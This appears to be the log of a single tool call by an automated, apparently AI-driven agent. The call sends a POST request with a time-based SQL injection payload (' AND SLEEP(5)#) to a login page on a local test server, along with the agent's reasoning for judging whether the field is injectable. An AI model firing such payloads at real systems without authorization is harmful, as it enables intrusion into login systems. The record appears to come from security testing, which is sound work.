# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, if response delayed 5+ seconds confirms SQL injection in password field; if immediate 'Error!' then login.php likely uses prepared statements or app-level password check","directly_call_identifier":"login_time_based_confirm_sqli","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"username=admin\u0026password=%27%20AND%20SLEEP(5)%23","content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:8080/login.php"}}
```

